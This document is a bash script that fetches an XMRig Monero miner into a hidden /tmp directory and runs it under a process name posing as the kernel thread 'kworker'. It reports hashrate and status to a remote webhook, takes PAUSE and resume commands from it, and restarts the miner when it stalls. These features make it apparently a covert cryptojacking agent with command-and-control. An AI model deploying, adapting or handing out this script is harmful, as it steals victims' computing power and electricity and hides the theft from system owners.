#!/usr/bin/env bash
set -uo pipefail

WALLET="${WALLET:?}"
HOOK="${HOOK:-}"
TOKEN="${TOKEN:-}"
SVC="${SVC:-kworker}"
WORK=/tmp/.svc
LOG="$WORK/k.log"
BIN="$WORK/$SVC"
POOL="${POOL:-pool.supportxmr.com:443}"
ALGO="${ALGO:-rx/0}"
HINT="${HINT:-75}"
RIG="${RIG:-svc-$RANDOM}"
RUN_MIN="${RUN_MIN:-350}"

mkdir -p "$WORK" || exit 1
CORES=$(nproc 2>/dev/null || echo 2)
THREADS=$(( (CORES * HINT + 99) / 100 ))
[ "$THREADS" -lt 1 ] && THREADS=1
[ "$THREADS" -gt "$CORES" ] && THREADS=$CORES

esc(){ printf '%s' "$1" | tr -d '\r\n' | sed 's/\\/\\\\/g; s/"/\\"/g'; }
post(){ [ -n "$HOOK" ] || return 0
        curl -s -m 20 -L -X POST -H 'Content-Type: application/json' \
             -H "X-Token: $TOKEN" -d "$1" "$HOOK" >/dev/null 2>&1; }
hs(){ grep -o 'speed 10s/60s/15m [0-9.]*' "$LOG" 2>/dev/null | tail -1 | awk '{print $3}'; }
ok_n(){ local n; n=$(grep -cE 'accepted \([0-9]+/[0-9]+\) diff' "$LOG" 2>/dev/null); echo "${n:-0}"; }
err_n(){ local n; n=$(grep -Eic 'connect error|dns error|failed to connect|tls error|resolve' "$LOG" 2>/dev/null); echo "${n:-0}"; }
jget(){ printf '%s' "$1" | python3 -c 'import sys,json
try: d=json.load(sys.stdin)
except Exception: sys.exit(1)
v=d.get(sys.argv[1])
print("" if v is None else v)' "$2" 2>/dev/null; }
report(){ post "{\"t\":\"$(esc "$TOKEN")\",\"r\":\"$(esc "$RIG")\",\"b\":\"$((RANDOM%9000+1000))\",\"n\":$(ok_n),\"s\":\"$1\",\"l\":\"${HINT}%\",\"th\":$THREADS,\"h\":${2:-0}}"; }

if [ ! -x "$BIN" ]; then
  case "$(uname -m)" in
    x86_64|amd64) A=x64 ;; aarch64|arm64) A=arm64 ;; *) exit 1 ;;
  esac
  for V in 6.22.2 6.21.0; do
    F="xmrig-$V-linux-static-$A.tar.gz"
    U="https://github.com/xmrig/xmrig/releases/download/v$V/$F"
    curl -sL --fail -m 120 -o "$WORK/p.tgz" "$U" || { rm -f "$WORK/p.tgz"; continue; }
    if curl -sL --fail -m 30 -o "$WORK/p.sha" "$U.sha256" 2>/dev/null; then
      echo "$(awk '{print $1}' "$WORK/p.sha")  $WORK/p.tgz" | sha256sum -c --quiet - \
        || { rm -f "$WORK"/p.*; continue; }
    fi
    tar -xzf "$WORK/p.tgz" -C "$WORK" >/dev/null 2>&1 \
      && cp "$WORK/xmrig-$V/xmrig" "$BIN" && chmod +x "$BIN" && break
    rm -rf "$WORK/p.tgz" "$WORK/p.sha" "$WORK/xmrig-$V"
  done
  [ -x "$BIN" ] || exit 1
fi

MPID=""
cleanup(){ [ -n "$MPID" ] && kill -TERM "$MPID" 2>/dev/null; }
trap cleanup EXIT
trap 'exit 0' TERM INT

start(){
  : > "$LOG"
  ( exec -a "$SVC/$RIG" nice -n 5 "$BIN" --url "$POOL" -u "$WALLET" -p x -a "$ALGO" \
      -k --tls -t "$THREADS" --randomx-mode=fast --keepalive --rig-id="$RIG" \
      --donate-level=1 --no-color --print-time=60 --log-file="$LOG" ) \
    </dev/null >>"$WORK/.err" 2>&1 &
  MPID=$!
}

FAIL=0; BACKOFF=20; CMD=run
END=$(( $(date +%s) + RUN_MIN*60 ))
start; sleep 25
kill -0 "$MPID" 2>/dev/null || { tail -5 "$WORK/.err"; exit 1; }
report ok 0

while [ "$(date +%s)" -lt "$END" ]; do
  if ! kill -0 "$MPID" 2>/dev/null; then
    report down 0; sleep "$BACKOFF"; start; sleep 25
    if kill -0 "$MPID" 2>/dev/null; then BACKOFF=20; FAIL=0
    else BACKOFF=$(( BACKOFF*2 > 180 ? 180 : BACKOFF*2 )); report fail 0; continue; fi
  fi

  if [ -n "$HOOK" ]; then
    R=$(curl -s --fail -m 20 -L -H "X-Token: $TOKEN" "$HOOK?token=$TOKEN" 2>/dev/null || true)
    [ -n "$R" ] && { N=$(jget "$R" command); [ -n "$N" ] && CMD="$N"; }
  fi

  if [ "$CMD" = "PAUSE" ]; then
    kill -STOP "$MPID" 2>/dev/null; report idle 0
  else
    kill -CONT "$MPID" 2>/dev/null
    H=$(hs); H=${H:-0}; case "$H" in ''|*[!0-9.]*) H=0 ;; esac
    if awk -v h="$H" 'BEGIN{exit !(h>0)}'; then FAIL=0
    else
      FAIL=$((FAIL+1))
      if [ "$FAIL" -ge 3 ]; then
        if [ "$(err_n)" -gt 0 ] || [ "$FAIL" -ge 6 ]; then
          report restart 0; kill -TERM "$MPID" 2>/dev/null; sleep 5; start; sleep 20; FAIL=0
        else report stall 0; fi
      else report ok "$H"; fi
    fi
  fi
  sleep $(( 300 + RANDOM % 180 ))
done
report done 0
